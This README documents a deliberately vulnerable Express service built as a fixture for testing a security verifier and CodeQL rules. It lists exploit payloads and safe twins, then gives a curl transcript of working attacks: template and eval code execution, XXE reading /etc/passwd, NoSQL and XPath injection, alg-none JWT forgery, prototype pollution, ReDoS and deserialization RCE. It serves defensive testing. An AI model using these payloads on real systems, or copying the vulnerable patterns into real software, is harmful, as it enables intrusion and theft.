# js-vulnapp-extra

Deliberately vulnerable Express service: a fixture for the spector verifier's newer exploitation
families. **Never deploy.** It is a copy of `js-vulnapp` (path read, command injection, SQL
injection, SSRF, reflected XSS, unchanged) plus the routes of `extraRoutes()` in `server.js`.

- `server.js`: one Express 5 app with every route.
- `package.json` pins the direct dependencies (`express@5.2.1`, `sql.js@1.17.0`, `ejs@7.0.2`,
  `libxmljs@1.0.11`, `xpath@0.1.0`, `@xmldom/xmldom@0.9.12`, `mongodb@7.9.1`, `cors@2.8.6`,
  `jsonwebtoken@9.0.3`, `js-yaml@4.3.2`, `js-yaml-js-types@1.0.1`, `node-serialize@0.0.4`) and
  overrides three transitive ones (`qs@6.17.1`, `bson@7.3.4`, `@mongodb-js/saslprep@1.6.3`).
  `package-lock.json` (lockfile v3, 158 packages, all from registry.npmjs.org) pins the rest.
  Every locked version was published on or before 2026-11-26 (checked against the 2026-12-03
  cutoff with `../validation/lockdates.js`).
- `libxmljs` is a native module. It has no prebuilt binary for Node 22, so `npm ci` compiles it
  (python3, make and g++ are needed; `node:22-bookworm` has them). The first install took about
  6 minutes on the validation host, most of it downloading.
- The `/nosql` routes use MongoDB at `$MONGO_URL` (default `mongodb://127.0.0.1:27017`). The
  program connects on first use and seeds `vulnapp.users` (it deletes the collection's documents,
  then inserts alice and bob). Without a server, only those two routes answer 503. The
  validation used `mongo:7`.
- `$JWT_SECRET` is the key `/jwt/login` signs with. When it is unset, a random key is used for
  the run.
- It listens on `$HOST:$PORT`. By default that is `0.0.0.0:8080`.
- Paths are relative to the start directory: it reads `public/`.
- It needs Node 22 or later. It was validated on Node 22.24.0 with npm 10.9.9.

Install and run:

```sh
npm ci
cd /app && PORT=8080 MONGO_URL=mongodb://mongo:27017 npm start   # = node server.js
```

The server is ready once it prints `js-vulnapp-extra listening on <host>:<port>` (stdout).

**State.** Prototype pollution lasts until the program restarts: once
`Object.prototype.banner` is set, `/proto/banner` shows it until restart. Use a fresh nonce per
probe. The ReDoS, regex-injection and loop routes block Node's event loop while they run, so
every other request waits too.

## Routes

The five inherited routes (`/files`, `/ping`, `/users`, `/fetch`, `/greet`) and their safe twins
are described in `js-vulnapp/README.md`. These are the added ones. "Nonce" is a fresh random
marker per run.

| Route | Input (where) | Class | Exploit | Oracle (proof) | Safe twin |
|---|---|---|---|---|---|
| `GET /render` | `template` (query) to `ejs.render(template)` | CWE-1336 / CWE-94 template injection | `<%= 7*191 %>`; `<%= process.getBuiltinModule('child_process').execSync('id') %>` | `1337`; `uid=` | `GET /safe/render` |
| `POST /xml` | raw body to `libxmljs.parseXml(body, {noent: true})`; the root's text is returned | CWE-611 XXE | `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>` | `root:x:0:0:` in the body | `POST /safe/xml` |
| `GET /xpath/user` | `name` (query) spliced into `xpath.select("//user[name='" + name + "']/email")` | CWE-643 XPath injection | `x'] \| //secret \| //x['` | `alice-secret`, `bob-secret` (a normal name returns one email) | `GET /safe/xpath/user` |
| `POST /nosql/login` | JSON `name`, `password` into `users.findOne({name, password})` (MongoDB) | CWE-943 NoSQL injection | `{"name":"alice","password":{"$ne":null}}` | 200 `{"name":"alice","role":"admin"}`; a wrong password gives 401 | `POST /safe/nosql/login` |
| `GET /redirect` | `next` (query) to `res.redirect` | CWE-601 open redirect | `next=https://evil.example/` | 302, `Location: https://evil.example/` | `GET /safe/redirect` |
| `GET /cors/account` | the `Origin` header is echoed into `Access-Control-Allow-Origin`, with `Access-Control-Allow-Credentials: true` | CWE-942 CORS | `Origin: https://evil.example` | both headers echo the origin; the body has the account's `apiKey` | `GET /safe/cors/account` |
| `GET /cors/pkg/account` | `cors({origin: true, credentials: true})` | CWE-942 CORS | `Origin: https://evil.example` | the same two headers | `GET /safe/cors/pkg/account` |
| `GET /jwt/me` | Bearer token to `jwt.verify(token, null, {algorithms: ["none"]})` | CWE-347 JWT not verified | unsigned token `{"alg":"none"}` . `{"sub":"mallory","role":"admin"}` . (empty signature) | 200 `{"sub":"mallory","role":"admin","admin":true}` | `GET /safe/jwt/me` (`POST /jwt/login` issues a real HS256 token) |
| `GET /eval` | `expr` (query) to `eval` (direct eval, so module scope and `require` are visible) | CWE-94 code injection | `require('child_process').execSync('id').toString()` | `uid=` | `GET /safe/eval` |
| `POST /proto/preferences` | JSON body deep-merged by `deepMerge` (follows `__proto__`) | CWE-1321 prototype pollution | `{"__proto__":{"banner":"pp-<nonce>"}}` | `GET /proto/banner` answers `pp-<nonce>` (it answers `welcome` before) | `POST /safe/proto/preferences` |
| `POST /proto/setting` | form `section`, `key`, `value`: `SETTINGS[section][key] = value` | CWE-1321 prototype pollution | `section=__proto__&key=banner&value=set-<nonce>` | `GET /proto/banner` answers `set-<nonce>` | `POST /safe/proto/setting` |
| `GET /redos/username` | `value` (query) against `/^([a-z0-9]+\s?)*$/i` | CWE-1333 ReDoS (exponential) | `a` repeated N times, then `!` | time grows about 4x per 2 letters: N=28 1.2 s, N=30 4.6 s | `GET /safe/redos/username` |
| `POST /redos/trim` | text body `.replace(/^\s+\|\s+$/g, "")` | CWE-1333 ReDoS (polynomial) | `x` + N spaces + `x` | quadratic: N=10k 0.11 s, 20k 0.45 s, 40k 1.77 s | `POST /safe/redos/trim` |
| `GET /regex/search` | `pattern` (query) to `new RegExp(pattern)`, tested on `text` | CWE-730 regex injection | `pattern=^(a+)+$`, `text=` N `a` + `!` | N=28: 1.27 s | `GET /safe/regex/search` |
| `POST /loop/sum` | JSON `items` (any value), looped to `items.length` | CWE-834 loop bound injection | `{"items":{"length":1000000000}}` | 2.6 s, growing 10x per 10x `length`; `[1,2,3]` returns at once | `POST /safe/loop/sum` |
| `GET /stack/parse` | `json` (query) to `JSON.parse`; the error's `stack` is the response | CWE-209 stack trace exposure | `json={` | 500 with `at /app/server.js:528:21` and `node_modules` paths | `GET /safe/stack/parse` |
| `POST /cookie/login` | none | CWE-614 / CWE-1004 cookie flags | `POST` | `Set-Cookie: session_id=…; Path=/` with no HttpOnly, Secure or SameSite | `POST /safe/cookie/login` |
| `POST /yaml/profile` | text body to `yaml.load(body, {schema: DEFAULT_SCHEMA.extend(js-yaml-js-types.all)})`; replies `"Hello " + profile.name` | CWE-502 unsafe deserialization | `name: { toString: !!js/function "function() { return process.getBuiltinModule('child_process').execSync('id').toString() }" }` | `Hello uid=…` (the string concatenation calls the injected `toString`) | `POST /safe/yaml/profile` |
| `POST /session/restore` | text body to `serialize.unserialize` (node-serialize) | CWE-502 deserialization to code execution | `{"r":"_$$ND_FUNC$$_function(){ return require(\"child_process\").execSync(\"id\").toString() }()"}` | `{"r":"uid=…"}` | `POST /safe/session/restore` |

Safe twins are true negatives. Each one must come out `not-reproduced`:

| Safe route | Defence | Response to the exploit |
|---|---|---|
| `GET /safe/render` | fixed template; the input is escaped data | `Template preview: &lt;%= 7*191 %&gt;` |
| `POST /safe/xml` | a `<!DOCTYPE` is refused, and parsing runs with `noent: false, nonet: true` | 400 `DTDs are not accepted`; `<r>plain text</r>` gives `plain text` |
| `GET /safe/xpath/user` | constant expression; the name is compared in JavaScript | 404 `no such user`; `alice` gives her email |
| `POST /safe/nosql/login` | `name` and `password` must be strings, matched with `$eq` | 400 `name and password must be strings`; the right password gives 200 |
| `GET /safe/redirect` | a local path only: one leading `/`, not `//` or `/\`, no control characters | 400 `only local paths`; `/health` gives 302 to `/health` |
| `GET /safe/cors/account` | origin allow-list (`https://app.example.com`), `Vary: Origin` | no `Access-Control-Allow-Origin` for `https://evil.example` |
| `GET /safe/cors/pkg/account` | `cors({origin: ["https://app.example.com"], credentials: true})` | no `Access-Control-Allow-Origin` (only `Access-Control-Allow-Credentials` is sent) |
| `GET /safe/jwt/me` | `jwt.verify(token, JWT_SECRET, {algorithms: ["HS256"]})` | 401 `invalid token`; a `/jwt/login` token gives 200 with role `user` |
| `GET /safe/eval` | integer `+ - *` parsed by hand; nothing is evaluated | 400; `6*7` gives `42` |
| `POST /safe/proto/preferences` | own keys only, skipping `__proto__`, `constructor` and `prototype` | `{"theme":"light"}`; `/proto/banner` is unchanged |
| `POST /safe/proto/setting` | only existing sections; prototype keys are refused | 400 `unknown setting` |
| `GET /safe/redos/username` | unambiguous `/^[a-z0-9]+(\s[a-z0-9]+)*$/i` and at most 64 characters | N=30 takes 2 ms |
| `POST /safe/redos/trim` | `String.prototype.trim` | N=40k takes 2 ms |
| `GET /safe/regex/search` | the pattern is escaped (a literal match) | N=28 takes 2 ms |
| `POST /safe/loop/sum` | `Array.isArray(items)` and at most 10000 items | 400 in 2 ms |
| `GET /safe/stack/parse` | fixed message; the stack goes to stderr | 400 `invalid JSON` |
| `POST /safe/cookie/login` | `{httpOnly: true, secure: true, sameSite: "strict"}` | `…; HttpOnly; Secure; SameSite=Strict` |
| `POST /safe/yaml/profile` | `yaml.load` with the default schema | 400 `invalid yaml` (unknown tag); `name: bob` gives `Hello bob` |
| `POST /safe/session/restore` | `JSON.parse` | the `_$$ND_FUNC$$_` string comes back unchanged |

### Notes for oracles

- **Template injection:** EJS has no sandbox. `process.mainModule.require` also works (CommonJS
  main). `ejs.render` is a `js/code-injection` sink. CodeQL has no separate JavaScript SSTI rule.
- **Prototype pollution gadget:** Express 5.2.1's `json spaces` setting is **not** a gadget.
  After `{"__proto__":{"json spaces":4}}` is merged, `res.json` output is still compact (see the
  transcript). Express reads `app.settings` through its own properties, so the fixture's own
  gadget is `/proto/banner`. Polluted enumerable keys also show up in later `for…in` merges
  (`"banner":"set-…"` in the transcript).
- **JWT:** `js/jwt-missing-verification` only matches `jsonwebtoken.verify(token, <falsy key>)`.
  `jwt.decode()` used as authentication is not modeled by any rule in the security-extended
  suite, so this route uses `verify(token, null, {algorithms: ["none"]})`. That call accepts an
  unsigned token.
- **node-serialize:** CodeQL classifies `unserialize` as a `js/code-injection` sink.
  `js/unsafe-deserialization` covers js-yaml with an unsafe schema (here
  `js-yaml-js-types`). Each of the two deserialization routes therefore has its own rule.
- **SSRF evidence without a marker:** `/fetch?url=http://<mongo-host>:27017/` returns MongoDB's
  "It looks like you are trying to access MongoDB over HTTP" banner.
- **ReDoS timing:** V8's irregexp is fast at small sizes (N=22 takes about 20 ms). Use N of 28
  or more and compare against the safe twin and against smaller N.

## CodeQL rules (static check)

Command (on PGX, canary binary rev `b943dbe23b1e`, CodeQL 2.27.7,
`javascript-security-extended.qls`; 37 s):

```sh
export RUSTSPECTOR_CODEQL=$HOME/rustspector/codeql/codeql
timeout 2400 nice -n 10 $HOME/rustspector-online/bin-canary/codeql-spector scan js-vulnapp-extra --language javascript \
  --scan-runtime docker --ram 4096 --threads 2 --codeql-query-test --keep-sarif $O/x.sarif --format json --output $O/x.json
```

The SARIF and the report are in `../validation/js.sarif` and `../validation/js.json`. Rule ids
by line are in `../validation/js-rules.txt`. Extraction was complete.

| Route | Rule id | Alert raised | Where (server.js) | Adapter class |
|---|---|---|---|---|
| `GET /files` (inherited) | `js/path-injection` | **no** | none (also absent for js-vulnapp: `fs.readFile(path.join("public", name))` is not reported) | none |
| `GET /ping` (inherited) | `js/command-line-injection` | yes | 129 | command-injection |
| `GET /users` (inherited) | `js/sql-injection` | **no** | none (sql.js `db.exec` is not modeled) | none |
| `GET /fetch` (inherited) | `js/request-forgery` | yes | 173 (and `/safe/fetch` at 188) | ssrf |
| `GET /greet` (inherited) | `js/reflected-xss` | yes | 205 | xss |
| `GET /render` | `js/code-injection` (EJS template sink) | yes | 229 | code-injection |
| `POST /xml` | `js/xxe` | yes | 246 | xxe |
| `GET /xpath/user` | `js/xpath-injection` | yes | 271 | xpath-injection |
| `POST /nosql/login` | `js/sql-injection` (query object) | yes | 300 | nosql-injection |
| `GET /redirect` | `js/server-side-unvalidated-url-redirection` | yes | 324 (and `/safe/redirect` at 331) | url-redirection |
| `GET /cors/account` | `js/cors-misconfiguration-for-credentials` | yes | 339 | cors-misconfiguration |
| `GET /cors/pkg/account` | `js/cors-permissive-configuration` | yes | 357 | cors-misconfiguration |
| `GET /jwt/me` | `js/jwt-missing-verification` | yes | 377 | jwt-unverified |
| `GET /eval` | `js/code-injection` | yes | 400 | code-injection |
| `POST /proto/preferences` | `js/prototype-pollution-utility` | yes | 628 (`deepMerge`) | not in the catalog |
| `POST /proto/setting` | `js/prototype-polluting-assignment` | yes | 432 | not in the catalog |
| `GET /redos/username` | `js/redos` | yes | 458 | redos |
| `POST /redos/trim` | `js/polynomial-redos` | yes | 474 | redos |
| `GET /regex/search` | `js/regex-injection` | yes | 488 | regex-injection |
| `POST /loop/sum` | `js/loop-bound-injection` | yes | 507 | resource-exhaustion |
| `GET /stack/parse` | `js/stack-trace-exposure` | yes | 530 | stack-trace-exposure |
| `POST /cookie/login` | `js/clear-text-cookie` | yes | 547 | not in the catalog |
| `POST /cookie/login` | `js/client-exposed-cookie` | yes | 547 | not in the catalog |
| `POST /yaml/profile` | `js/unsafe-deserialization` | yes | 562 | deserialization |
| `POST /session/restore` | `js/code-injection` (node-serialize) | yes | 585 | code-injection |

The scan also raised these other alerts:
- `js/remote-property-injection`: 431, 432, 444 (`/safe/proto/setting`), 628 and 641 (`safeMerge`).
- `js/missing-rate-limiting` on eight handlers.

Flagged safe twins (`/safe/fetch`, `/safe/redirect`, `/safe/proto/setting`, `safeMerge`) are
negative controls. The verifier must still answer `not-reproduced` for them.

Three routes had to be reshaped before CodeQL reported them:
- `js/stack-trace-exposure` treats string-concatenation operands as barriers, so `err.stack + "\n"`
  is not reported. The route sends `err.stack` as it is.
- `js/polynomial-redos` requires flow inside the source's call context
  (`FeatureHasSourceCallContext`). A helper that reads `req.body` and returns it loses the flow,
  so the route reads `req.body` itself.
- `js/prototype-pollution-utility` did not recognize a merge that first creates `target[key] = {}`.
  The canonical shape (`if (isObject(dst[key]) && isObject(src[key])) merge(dst[key], src[key]); else dst[key] = src[key]`) is reported.

## Transcript

Run on PGX from a client container (`node:22-bookworm`, uid 1000) on a private Docker network.
`T` is the app container, `fix2-jvc-mongo` is `mongo:7`, and the app was restarted just before.
The commands are in `../validation/js.cmds`, and `../validation/run.sh` prints each one
before running it.

```text
T=http://fix2-jvc-js:8080

# setup: a fresh nonce for this run
$ head -c6 /dev/urandom | od -An -tx1 | tr -d ' \n' > /tmp/n; cat /tmp/n; echo
95fed8b65668

# inherited from js-vulnapp: path read, command injection, SQL injection, SSRF, XSS
$ curl -s "$T/files?name=../../../../../../etc/passwd" | head -1
root:x:0:0:root:/root:/bin/bash
$ curl -s "$T/safe/files?name=../../../../../../etc/passwd"
forbidden
$ curl -sG "$T/ping" --data-urlencode 'host=x; id'
pinging x
uid=1000(node) gid=1000(node) groups=1000(node)
$ curl -sG "$T/safe/ping" --data-urlencode 'host=x; id'
pinging x; id
$ curl -sG "$T/users" --data-urlencode "name=' UNION SELECT secret FROM users--"
alice-secret
bob-secret
$ curl -sG "$T/safe/users" --data-urlencode "name=' UNION SELECT secret FROM users--"
$ curl -s "$T/fetch?url=http://fix2-jvc-mongo:27017/" | head -c 120; echo
It looks like you are trying to access MongoDB over HTTP on the native driver port.

$ curl -s "$T/safe/fetch?url=http://fix2-jvc-mongo:27017/"
host not allowed
$ curl -sG "$T/greet" --data-urlencode "name=<script>alert('$(cat /tmp/n)')</script>"; echo
<!doctype html><html><body><h1>Hello, <script>alert('95fed8b65668')</script>!</h1></body></html>
$ curl -sG "$T/safe/greet" --data-urlencode "name=<script>alert('$(cat /tmp/n)')</script>"; echo
<!doctype html><html><body><h1>Hello, &lt;script&gt;alert(&#39;95fed8b65668&#39;)&lt;/script&gt;!</h1></body></html>

# template injection (EJS): GET /render vs /safe/render
$ curl -sG "$T/render" --data-urlencode 'template=<%= 7*191 %>'; echo
1337
$ curl -sG "$T/render" --data-urlencode "template=<%= process.getBuiltinModule('child_process').execSync('id') %>"
uid=1000(node) gid=1000(node) groups=1000(node)
$ curl -sG "$T/safe/render" --data-urlencode 'template=<%= 7*191 %>'
Template preview: &lt;%= 7*191 %&gt;

# XXE (libxmljs noent): POST /xml vs /safe/xml
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' "$T/xml" | head -2
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' "$T/safe/xml"
DTDs are not accepted
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<r>plain text</r>' "$T/safe/xml"; echo
plain text

# XPath injection: GET /xpath/user vs /safe/xpath/user
$ curl -s "$T/xpath/user?name=alice"
alice@example.com
$ curl -sG "$T/xpath/user" --data-urlencode "name=x'] | //secret | //x['"
alice-secret
bob-secret
$ curl -s "$T/safe/xpath/user?name=alice"
alice@example.com
$ curl -sG "$T/safe/xpath/user" --data-urlencode "name=x'] | //secret | //x['"
no such user

# NoSQL injection (MongoDB query object): POST /nosql/login vs /safe/nosql/login
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"alice","password":"wrong"}' "$T/nosql/login"
invalid credentials
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"alice","password":{"$ne":null}}' "$T/nosql/login"; echo
{"name":"alice","role":"admin"}
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"alice","password":{"$ne":null}}' "$T/safe/nosql/login"
name and password must be strings
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"alice","password":"alice-pw-7f3a"}' "$T/safe/nosql/login"; echo
{"name":"alice","role":"admin"}

# open redirect: GET /redirect vs /safe/redirect
$ curl -s -o /dev/null -D - "$T/redirect?next=https://evil.example/" | grep -i -e '^HTTP' -e '^location'
HTTP/1.1 302 Found
Location: https://evil.example/
$ curl -s -D - "$T/safe/redirect?next=https://evil.example/" | grep -i -e '^HTTP' -e '^location' -e 'only'
HTTP/1.1 400 Bad Request
only local paths
$ curl -s -o /dev/null -D - "$T/safe/redirect?next=//evil.example/" | grep -i -e '^HTTP' -e '^location'
HTTP/1.1 400 Bad Request
$ curl -s -o /dev/null -D - "$T/safe/redirect?next=/health" | grep -i -e '^HTTP' -e '^location'
HTTP/1.1 302 Found
Location: /health

# CORS: GET /cors/account and /cors/pkg/account vs their /safe twins
$ curl -s -D - -H 'Origin: https://evil.example' "$T/cors/account" | grep -i -e '^access-control' -e apiKey
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
{"user":"alice","email":"alice@example.com","apiKey":"ak_live_alice_0001"}
$ curl -s -D - -H 'Origin: https://evil.example' "$T/safe/cors/account" | grep -i -e '^access-control' -e '^vary'
Vary: Origin
$ curl -s -D - -H 'Origin: https://app.example.com' "$T/safe/cors/account" | grep -i -e '^access-control'
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Credentials: true
$ curl -s -D - -H 'Origin: https://evil.example' "$T/cors/pkg/account" | grep -i -e '^access-control'
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
$ curl -s -D - -H 'Origin: https://evil.example' "$T/safe/cors/pkg/account" | grep -i -e '^access-control' -e '^vary'
Vary: Origin
Access-Control-Allow-Credentials: true

# JWT signature not verified: GET /jwt/me vs /safe/jwt/me with an unsigned (alg none) token
$ b64() { base64 -w0 | tr '+/' '-_' | tr -d '='; }; echo "$(printf '{"alg":"none","typ":"JWT"}' | b64).$(printf '{"sub":"mallory","role":"admin"}' | b64)." > /tmp/none.jwt; cat /tmp/none.jwt
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJtYWxsb3J5Iiwicm9sZSI6ImFkbWluIn0.
$ curl -s -H "Authorization: Bearer $(cat /tmp/none.jwt)" "$T/jwt/me"; echo
{"sub":"mallory","role":"admin","admin":true}
$ curl -s -H "Authorization: Bearer $(cat /tmp/none.jwt)" "$T/safe/jwt/me"
invalid token
$ TOKEN=$(curl -s -X POST -d user=alice "$T/jwt/login" | sed 's/.*"token":"\([^"]*\)".*/\1/'); curl -s -H "Authorization: Bearer $TOKEN" "$T/safe/jwt/me"; echo
{"sub":"alice","role":"user","admin":false}

# code injection (eval): GET /eval vs /safe/eval
$ curl -sG "$T/eval" --data-urlencode 'expr=6*7'
42
$ curl -sG "$T/eval" --data-urlencode "expr=require('child_process').execSync('id').toString()"
uid=1000(node) gid=1000(node) groups=1000(node)

$ curl -sG "$T/safe/eval" --data-urlencode "expr=require('child_process').execSync('id').toString()"
only integer arithmetic (+ - *) is accepted
$ curl -sG "$T/safe/eval" --data-urlencode 'expr=6*7'
42

# prototype pollution: POST /proto/preferences (deep merge), POST /proto/setting (assignment), gadget GET /proto/banner
$ curl -s "$T/proto/banner"
welcome
$ curl -s -X POST -H 'Content-Type: application/json' -d "{\"__proto__\":{\"banner\":\"safe-$(cat /tmp/n)\"}}" "$T/safe/proto/preferences"; echo
{"theme":"light"}
$ curl -s "$T/proto/banner"
welcome
$ curl -s -X POST -H 'Content-Type: application/json' -d "{\"__proto__\":{\"banner\":\"pp-$(cat /tmp/n)\"}}" "$T/proto/preferences"; echo
{"theme":"light"}
$ curl -s "$T/proto/banner"
pp-95fed8b65668
$ curl -s -X POST -d section=__proto__ -d key=banner -d "value=safe-set-$(cat /tmp/n)" "$T/safe/proto/setting"
unknown setting
$ curl -s "$T/proto/banner"
pp-95fed8b65668
$ curl -s -X POST -d section=__proto__ -d key=banner -d "value=set-$(cat /tmp/n)" "$T/proto/setting"; echo
{"ui":{"theme":"light"},"mail":{"sender":"noreply@example.com"}}
$ curl -s "$T/proto/banner"
set-95fed8b65668
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"a":{"b":1}}' "$T/safe/proto/preferences"; echo
{"theme":"light","a":{"b":1}}
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"__proto__":{"json spaces":4}}' "$T/proto/preferences"; echo
{"theme":"light","banner":"set-95fed8b65668"}
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"a":{"b":1}}' "$T/safe/proto/preferences"; echo
{"theme":"light","a":{"b":1}}

# ReDoS (exponential): GET /redos/username vs /safe/redos/username (value = N letters + "!")
$ for n in 20 24 28 30; do printf 'n=%s ' $n; curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' "$T/redos/username?value=$(printf 'a%.0s' $(seq $n))!"; done
n=20 200 0.026841s
n=24 200 0.075556s
n=28 200 1.165603s
n=30 200 4.612401s
$ for n in 30; do printf 'n=%s ' $n; curl -s -w '%{http_code} %{time_total}s ' "$T/safe/redos/username?value=$(printf 'a%.0s' $(seq $n))!"; done; echo
n=30 invalid
200 0.002650s 

# polynomial ReDoS: POST /redos/trim vs /safe/redos/trim (x + N spaces + x)
$ for n in 10000 20000 40000; do printf 'n=%s ' $n; python3 -c "print('x' + ' ' * $n + 'x', end='')" | curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' -X POST -H 'Content-Type: text/plain' --data-binary @- "$T/redos/trim"; done
n=10000 200 0.112799s
n=20000 200 0.448048s
n=40000 200 1.773078s
$ printf 'n=40000 '; python3 -c "print('x' + ' ' * 40000 + 'x', end='')" | curl -s -w '%{http_code} %{time_total}s\n' -X POST -H 'Content-Type: text/plain' --data-binary @- "$T/safe/redos/trim"
n=40000 length 40002
200 0.002438s

# regex injection: GET /regex/search vs /safe/regex/search (pattern ^(a+)+$, text = N letters + "!")
$ for n in 20 24 28; do printf 'n=%s ' $n; curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' -G "$T/regex/search" --data-urlencode 'pattern=^(a+)+$' --data-urlencode "text=$(printf 'a%.0s' $(seq $n))!"; done
n=20 200 0.050397s
n=24 200 0.082221s
n=28 200 1.270675s
$ printf 'n=28 '; curl -s -w ' %{http_code} %{time_total}s\n' -G "$T/safe/regex/search" --data-urlencode 'pattern=^(a+)+$' --data-urlencode "text=$(printf 'a%.0s' $(seq 28))!"
n=28 no match
 200 0.002276s

# loop bound injection: POST /loop/sum vs /safe/loop/sum
$ curl -s -X POST -H 'Content-Type: application/json' -d '{"items":[1,2,3]}' "$T/loop/sum"; echo
{"total":6}
$ for len in 10000000 100000000 1000000000; do printf 'length=%s ' $len; curl -s -w ' %{http_code} %{time_total}s\n' -X POST -H 'Content-Type: application/json' -d "{\"items\":{\"length\":$len}}" "$T/loop/sum"; done
length=10000000 {"total":0} 200 0.045377s
length=100000000 {"total":0} 200 0.269172s
length=1000000000 {"total":0} 200 2.619743s
$ curl -s -w ' %{http_code} %{time_total}s\n' -X POST -H 'Content-Type: application/json' -d '{"items":{"length":1000000000}}' "$T/safe/loop/sum"
items must be an array of at most 10000 numbers
 400 0.002317s

# stack trace exposure: GET /stack/parse vs /safe/stack/parse
$ curl -s -w '\n%{http_code}\n' "$T/stack/parse?json=%7B"
SyntaxError: Expected property name or '}' in JSON at position 1 (line 1 column 2)
    at JSON.parse (<anonymous>)
    at /app/server.js:528:21
    at Layer.handleRequest (/app/node_modules/router/lib/layer.js:169:33)
    at next (/app/node_modules/router/lib/route.js:163:13)
    at Route.dispatch (/app/node_modules/router/lib/route.js:123:3)
    at handle (/app/node_modules/router/index.js:449:11)
    at Layer.handleRequest (/app/node_modules/router/lib/layer.js:169:33)
    at /app/node_modules/router/index.js:309:15
    at processParams (/app/node_modules/router/index.js:619:12)
    at next (/app/node_modules/router/index.js:305:5)
500
$ curl -s -w '%{http_code}\n' "$T/safe/stack/parse?json=%7B"
invalid JSON
400

# cookie flags: POST /cookie/login vs /safe/cookie/login
$ curl -s -D - -o /dev/null -X POST "$T/cookie/login" | grep -i '^set-cookie'
Set-Cookie: session_id=d59078e1407b9b70f2ab583fa20a0006; Path=/
$ curl -s -D - -o /dev/null -X POST "$T/safe/cookie/login" | grep -i '^set-cookie'
Set-Cookie: session_id=b18dad4566e4593449a6905d44801a90; Path=/; HttpOnly; Secure; SameSite=Strict

# unsafe deserialization (js-yaml with js-yaml-js-types): POST /yaml/profile vs /safe/yaml/profile
$ printf '%s' "name: { toString: !!js/function \"function() { return process.getBuiltinModule('child_process').execSync('id').toString() }\" }" > /tmp/evil.yaml; cat /tmp/evil.yaml; echo
name: { toString: !!js/function "function() { return process.getBuiltinModule('child_process').execSync('id').toString() }" }
$ curl -s -X POST -H 'Content-Type: text/plain' --data-binary @/tmp/evil.yaml "$T/yaml/profile"
Hello uid=1000(node) gid=1000(node) groups=1000(node)

$ curl -s -X POST -H 'Content-Type: text/plain' --data-binary @/tmp/evil.yaml "$T/safe/yaml/profile"
invalid yaml
$ curl -s -X POST -H 'Content-Type: text/plain' --data-binary 'name: bob' "$T/safe/yaml/profile"
Hello bob

# node-serialize: POST /session/restore vs /safe/session/restore
$ printf '%s' '{"r":"_$$ND_FUNC$$_function(){ return require(\"child_process\").execSync(\"id\").toString() }()"}' > /tmp/evil.json; cat /tmp/evil.json; echo
{"r":"_$$ND_FUNC$$_function(){ return require(\"child_process\").execSync(\"id\").toString() }()"}
$ curl -s -X POST -H 'Content-Type: text/plain' --data-binary @/tmp/evil.json "$T/session/restore"; echo
{"r":"uid=1000(node) gid=1000(node) groups=1000(node)\n"}
$ curl -s -X POST -H 'Content-Type: text/plain' --data-binary @/tmp/evil.json "$T/safe/session/restore"; echo
{"r":"_$$ND_FUNC$$_function(){ return require(\"child_process\").execSync(\"id\").toString() }()"}
```
